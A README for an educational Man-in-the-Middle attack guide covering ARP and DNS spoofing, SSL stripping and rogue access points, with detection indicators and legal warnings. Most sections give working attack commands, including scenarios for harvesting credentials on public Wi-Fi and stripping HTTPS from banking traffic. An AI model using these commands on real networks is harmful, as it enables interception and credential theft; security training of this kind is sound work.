# 🔐 MITM Attack Guide

A comprehensive reference for understanding, executing, and detecting Man-in-the-Middle (MITM) attacks — for security professionals and ethical hackers.

> **⚠️ LEGAL WARNING: Only perform MITM attacks on networks and systems you own or have explicit written permission to test.** Unauthorized interception of communications is illegal under laws like the Computer Fraud and Abuse Act (CFAA), Wiretap Act, and similar international legislation. Violation can result in criminal charges, imprisonment, and substantial fines.

---

## 📂 Contents

* [What is MITM](#what-is-mitm)
* [MITM Attack Types](./MITM-Attack-Types.md)
* [Prerequisites & Lab Setup](./Prerequisites-Lab-Setup.md)
* [ARP Spoofing Attacks](./ARP-Spoofing-Attacks.md)
* [DNS Spoofing Attacks](./DNS-Spoofing-Attacks.md)
* [SSL Stripping Attacks](./SSL-Stripping-Attacks.md)
* [Session Hijacking](./Session-Hijacking.md)
* [Detection Methods](./Detection-Methods.md)
* [Defense & Mitigation](./Defense-Mitigation.md)
* [Tools & Frameworks](./Tools-Frameworks.md)
* [Real-World Case Studies](./Case-Studies.md)

---

## What is MITM?

A **Man-in-the-Middle (MITM)** attack is a cyberattack where an attacker secretly intercepts and potentially alters communication between two parties without their knowledge. The attacker positions themselves between the victim and their intended destination to:

- **Eavesdrop**: Capture sensitive data (credentials, session tokens, personal info)
- **Manipulate**: Modify data in transit (inject malicious code, alter transactions)
- **Impersonate**: Pose as either party to gain unauthorized access

### How MITM Fits in the Cyber Kill Chain

MITM attacks primarily operate in these phases:

1. **Exploitation Phase**: Exploiting trust in network protocols (ARP, DNS)
2. **Installation Phase**: Using the intercepted channel to deliver malware
3. **Command & Control**: Maintaining persistent access through the compromised channel

---

## 🚀 Quick Start

### Basic Network Position Check
```bash
# Check if you're in a position to perform MITM
ip route show
arp -a
```

### Simple ARP Spoofing (Lab Environment)
```bash
# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Start ARP spoofing with arpspoof
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1
```

### DNS Spoofing Setup
```bash
# Using dnsspoof from dsniff suite
dnsspoof -i eth0 -f hosts.txt
```

### SSL Strip Attack
```bash
# Start sslstrip
sslstrip -l 8080

# Redirect traffic with iptables
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080
```

### Packet Capture During Attack
```bash
# Capture traffic during MITM
tcpdump -i eth0 -w mitm_capture.pcap

# View captured credentials
tcpdump -A -r mitm_capture.pcap | grep -i "password\|user"
```

---

## 🎯 Common Attack Scenarios

### Scenario 1: Coffee Shop Wi-Fi Attack
**Goal**: Intercept user credentials on public Wi-Fi

```bash
# 1. Create rogue access point
hostapd rogue_ap.conf

# 2. Start DHCP server
dnsmasq -C dnsmasq.conf

# 3. Enable forwarding and capture
echo 1 > /proc/sys/net/ipv4/ip_forward
tcpdump -i wlan0 -w capture.pcap
```

### Scenario 2: Internal Network Reconnaissance
**Goal**: Intercept corporate traffic for credential harvesting

```bash
# 1. ARP poison the gateway and target
arpspoof -i eth0 -t 192.168.10.50 -r 192.168.10.1

# 2. Capture and parse credentials
ettercap -T -M arp:remote /192.168.10.1// /192.168.10.50//
```

### Scenario 3: SSL Strip on Banking Site
**Goal**: Downgrade HTTPS to HTTP

```bash
# 1. ARP poison
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1

# 2. Start SSL strip
sslstrip -a -l 8080 -w sslstrip.log

# 3. Redirect traffic
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080
```

---

## 🔧 Quick Troubleshooting

**"IP forwarding not working"**
```bash
# Verify forwarding is enabled
sysctl net.ipv4.ip_forward
# Should return: net.ipv4.ip_forward = 1

# If not, enable it
sudo sysctl -w net.ipv4.ip_forward=1
```

**"ARP spoofing not affecting target"**
```bash
# Check if target has static ARP entries
arp -a

# Increase poisoning rate
arpspoof -i eth0 -t TARGET_IP GATEWAY_IP -r
```

**"SSL strip not capturing HTTPS"**
```bash
# Ensure iptables rules are correct
iptables -t nat -L -n -v

# Check if sslstrip is listening
netstat -tulpn | grep sslstrip
```

**"No traffic captured"**
```bash
# Verify interface is in promiscuous mode
ifconfig eth0 promisc

# Check tcpdump permissions
sudo tcpdump -i eth0
```

---

## 🛡️ Detection Indicators

Watch for these red flags:

✅ **ARP Spoofing**
- Duplicate MAC addresses for same IP
- High volume of gratuitous ARP replies
- Multiple MAC addresses claiming gateway IP

✅ **DNS Spoofing**
- Multiple DNS responses for single query
- DNS replies from unexpected sources
- Suspiciously low TTL values (1-30 seconds)

✅ **SSL Stripping**
- HTTPS requests followed by HTTP responses
- Certificate warnings or errors
- Sudden protocol downgrade (443 → 80)

---

## ⚖️ Legal & Ethical Guidelines

### ✅ Authorized Testing
- Your own home/lab network
- Corporate networks with written authorization
- Bug bounty programs with explicit scope
- Educational lab environments (HackTheBox, TryHackMe)
- Penetration testing contracts with clear scope

### ❌ Unauthorized Activities
- Public Wi-Fi networks you don't control
- Corporate networks without permission
- Any network where users haven't consented
- Internet service provider networks
- Government or military networks

### Required Documentation
- Written authorization from network owner
- Clear scope definition (IP ranges, systems)
- Rules of engagement document
- Incident response plan
- Data handling procedures

---

## 📚 Learning Resources

### Books
- "The Hacker Playbook 3" by Peter Kim
- "Network Security Assessment" by Chris McNab
- "Practical Packet Analysis" by Chris Sanders

### Online Courses
- TryHackMe: Network Security Module
- HackTheBox: Active Directory Labs
- Offensive Security: PEN-200 (OSCP)

### Practice Platforms
- [TryHackMe](https://tryhackme.com/) - Guided labs
- [HackTheBox](https://www.hackthebox.com/) - Advanced challenges
- [PentesterLab](https://pentesterlab.com/) - Web security focus

### Tools Documentation
- [Wireshark User Guide](https://www.wireshark.org/docs/)
- [Ettercap Documentation](https://www.ettercap-project.org/doc/)
- [Bettercap Wiki](https://www.bettercap.org/)

---

## 🤝 Contributing

Found an error or want to add a technique? Open a PR!

**Contribution Guidelines:**
- Only include defensive/educational content
- Clearly mark legal requirements
- Provide working examples for lab environments
- Include detection methods for each attack

---

## 📄 License

MIT License — for educational and authorized security testing only.

**Disclaimer**: This repository is for educational purposes. The authors are not responsible for misuse of this information. Always obtain proper authorization before testing.

---

## 🔗 Related Projects

- [Nmap Cheat Sheet](https://github.com/Slayerp1/Nmap-cheat-sheet)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

**Last Updated**: February 2026
**Maintained by**: Security Research Community
